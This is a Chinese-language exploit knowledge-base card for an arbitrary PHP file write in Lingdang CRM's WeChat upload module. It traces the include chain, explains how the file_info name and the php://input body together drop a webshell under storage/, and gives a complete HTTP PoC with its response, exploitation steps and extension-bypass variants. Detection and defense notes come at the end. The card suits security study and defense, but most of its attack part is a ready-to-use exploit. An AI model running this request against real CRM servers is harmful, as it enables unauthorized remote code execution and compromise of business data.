---
id: web-generic-file-upload-lingdang-crm-uploadfile-php-input-filename-webshell
title: 灵当 CRM 微信模块任意 PHP 文件写入：沿 include 链进入 WeiXinApp uploadfile，file_info 控制文件名、php://input 提供内容落地 webshell
type: scenario
domain: web
path: web/generic/file-upload
technique: lingdang-crm-uploadfile-fileinfo-phpinput-arbitrary-write-webshell
tags:
- php
- file-upload
- php-input
- arbitrary-file-write
- webshell
- crm
- include-chain
cve: []
severity: critical
confidence: high
status: verified
created: '2026-12-10'
updated: '2026-12-10'
verification:
  verified_by: V1041
  verified_at: '2026-12-10T12:37:32+08:00'
  notes: 已对照原文与22图核对；weixinmp→Upload→WeiXinApp 三层 include 链、直访内层 globalStatic 未初始化报错、upload_save_file upload_status false 且目录未建、move_save_file 的 file_info/strrchr/time+rand 后缀与 php://input 写盘、上传后 phpinfo 执行均与图8-19一致；已修正 JSON 与 URL-encoded 分参机制说明及 Cookie 表述
url: /docs/web/generic/file-upload/web-generic-file-upload-lingdang-crm-uploadfile-php-input-filename-webshell/
draft: false
kb_aliases:
- move_save_file php://input
- file_info name 后缀可控
- WeiXinApp uploadfile
- upload_save_file upload_status false
- 灵当CRM 任意文件上传
- include 链初始化 globalStatic
---

## 一句话结论

灵当 CRM 微信模块的 `move_save_file` 在请求不含文件字段时用 `fopen('php://input','rb')` 读取原始 POST 体写盘，文件名取自 `json_decode($_REQUEST['file_info'])['name']` 并通过 `strrchr` 保留后缀、无任何后缀白名单；沿 `weixinmp/index.php?module=Upload&action=uploadfile` 的真实 include 链进入该函数并补齐 `openid/usid` 等前置参数后，发送 `file_info={"name":"test.php"}&<?php phpinfo();?>` 即可把请求体写进 `storage/` 下的可执行 PHP 文件，访问即 RCE。

## 原理

- **必须走真实 include 链**：内层 `WeiXinApp/modules/Upload/uploadfile.php` 依赖 `globalStatic::$root_directory` 等静态全局变量。直接访问该文件时变量为空，报 `Class 'globalStatic' not found`/`Trying to get property 'environment' of non-object`；正确路径是 `weixinmp/index.php` 末尾 `include($root_dir.'/weixinmp/modules/'.$module.'/index.php')`（module 可控）→ `Upload/index.php` 再按 `action` 包含 `uploadfile.php`，这样 bootstrap 已初始化，执行才能走到上传逻辑（前置还要满足 index.php 中 `empty($openid)`、`empty($_REQUEST['usid'])` 等 guard，原文以 usid=231 等参数通过，截图请求未携带 Cookie）。
- **两条写盘路径，一条坏一条通**：`related_module=Singin` 时调用 `upload_save_file($_FILES['file'])`，内部 `move_uploaded_file` 依赖目标目录已存在且进程有创建权限，原文实测返回 `upload_status:false`、文件未落地；不带该条件则走 `move_save_file`，它以另一种方式写文件。
- **文件名可控且不校验后缀**：`move_save_file` 里 `$fileinfo = json_decode($_REQUEST['file_info'], true); $fileName = $fileinfo["name"];`，随后 `$file_type = strrchr($fileName, '.')` 只取“最后一个点及之后”作为后缀，再拼成 `time().mt_rand() . $file_type`。`name=test.php` 就得到 `.php` 后缀的新文件名，过程中没有扩展名黑/白名单、没有 MIME/内容检测。
- **内容来自 php://input**：写盘分支先 `fopen("{$filePath}_{$chunk}.parttmp","wb")`，若 `$_FILES` 为空则 `fopen('php://input','rb')`，再 `while($buff=fread($in,4096)) fwrite($out,$buff)` 把原始 POST body 写入临时分片并 rename/合并。`php://input` 不受 `enable_post_data_reading` 之外的常规上传限制，也不要求 multipart——只要 body 是原始字节即可。
- **JSON 与 PHP 代码可以共存**：原文 body 为 `file_info={"name":"test.php"}&<?php phpinfo();?>`，PHP 按 urlencoded 规则以 `&` 分参后 `$_REQUEST['file_info']` 恰为合法 JSON `{"name":"test.php"}`（`<?php ...?>` 成为另一个无人读取的参数）；而 `php://input` 读到的是完整原始 body，写出的文件同时包含这段 JSON 文本和 PHP 代码，PHP 引擎只执行 `<?php ... ?>` 部分，因此 webshell 生效（浏览器访问上传文件直接执行 phpinfo）。
- **边界**：需要满足入口 guard（登录会话 Cookie、usid、openid 等按版本不同）；`storage/` 目录必须存在且可写（原文 `week3` 目录由业务/上传逻辑预先创建）；若 Web 服务器对 `storage/` 禁用了 PHP 解析，则需换目录或结合解析漏洞。

## 触发条件

- 目标为灵当 CRM，`/crm/weixinmp/index.php` 可访问且 `module=Upload&action=uploadfile` 的 include 链可达。
- 满足入口 guard 的参数（原文请求为 `userid=1&module=Upload&usid=231&action=uploadfile`，截图未携带 Cookie；若部署存在登录校验需自行补充会话）。
- 目标 `storage/` 存在可写子目录，Web 服务器会解析其中的 `.php`。
- 请求 `related_module` 不为 `Singin`（否则走 upload_save_file 分支）。

## 利用步骤

1. 画 include 链：`weixinmp/index.php`（含 guard 与 `include .../modules/<module>/index.php`）→ `Upload/index.php`（按 action include 同名 php）→ `Upload/uploadfile.php`（include `WeiXinApp/modules/Upload/uploadfile.php`）。
2. 直接访问内层文件确认不可用（`globalStatic` 未初始化报错），说明必须经外层入口。
3. 构造满足 guard 的请求：`POST /crm/weixinmp/index.php?userid=1&module=Upload&usid=231&action=uploadfile`，body 为 `file_info={"name":"test.php"}&<?php phpinfo();?>`（原文请求未带 Cookie，如部署要求登录态再补会话）。
4. 从 JSON 响应取 `result.list[0]` 的 `filename`、`filepath`、`filesuffixes`（原文返回 `174245901615046.php`、`storage/2025/March/week3/`、`php`）。
5. 访问 `/crm/storage/2025/March/week3/<filename>`，PHP 代码执行即 RCE；可换成一句话木马或更小的 payload。
6. 若响应显示 `upload_status:false` 文件未创建，说明命中了 upload_save_file 分支，去掉 `related_module=Singin` 改走 move_save_file，或换已存在的 storage 子目录。

## PoC

```http
POST /crm/weixinmp/index.php?userid=1&module=Upload&usid=231&action=uploadfile HTTP/1.1
Host: target:85
Content-Type: application/x-www-form-urlencoded
Content-Length: 48

file_info={"name":"test.php"}&<?php phpinfo();?>
```

```text
# 响应（节选）
{"code":1,"result":{"list":[{"filename":"174245901615046.php","filepath":"storage/2025/March/week3/",
"filesize":null,"filetype":null,"filesuffixes":"php","new_file_name":"174245901615046.php"}]}}
```

```text
# 上传文件内容（记事本查看）
file_info={"name":"test.php"}&<?php phpinfo();?>
# 浏览器访问 http://target:85/crm/storage/2025/March/week3/174245901615046.php → 执行 phpinfo，版本 PHP 7.2.34
```

说明：原文为授权审计演示，IP/会话/时间戳需替换；上传文件名为服务端 time()+rand 生成。未在本地复跑。

## 变体与关联

- 变体：`upload_save_file` 的 `$_FILES` 路径若能解决目录创建/权限问题，同样可用原始文件名与 `move_uploaded_file` 落地任意后缀。
- 变体：file_info 的 name 只取最后一个点后的后缀，`x.php.jpg` 会被改成 `.jpg`，应直接用 `x.php`；若目标加了后缀黑名单，可试 `.phtml/.pht/.php5` 或结合解析配置。
- 关联：[[web-php-file-inclusion-input-wrapper-post-code-webshell]]（php://input 作为 PHP 代码执行）、[[web-generic-file-upload-content-waf-shorttag-junkfilename-comment-eval-phpinput]]（php://input 与上传 WAF 组合）、同文章任意文件读取卡（常态下 data/pdf.php 可读 storage 内文件）。
- 审计要点：静态全局变量依赖 bootstrap，直接访问单文件往往报错；要把 include 链和 guard 一起看，真实可利用入口是外层路由。

## 检测与防御

- 检测：`module=Upload` 请求体中同时出现 `file_info=` 与 PHP 标签；`storage/` 目录出现 `时间戳+随机数.php` 形态的新文件（尤其大小异常、内容含 `<?php`）；访问 storage 下 PHP 文件的 200 响应；WAF 对 `php://input` 无感知，需靠文件监控与上传接口日志。
- 防御：上传功能强制后缀白名单 + `finfo`/`getimagesize` 内容校验 + 服务端重命名为无解析后缀；`storage/` 目录关闭 PHP 解析（Nginx `location ~* /storage/.*\.php$ { deny all; }`）；禁止直接写用户可控扩展名；对上传接口做鉴权与 CSRF 校验；文件完整性监控与 Web 目录新增 PHP 告警。
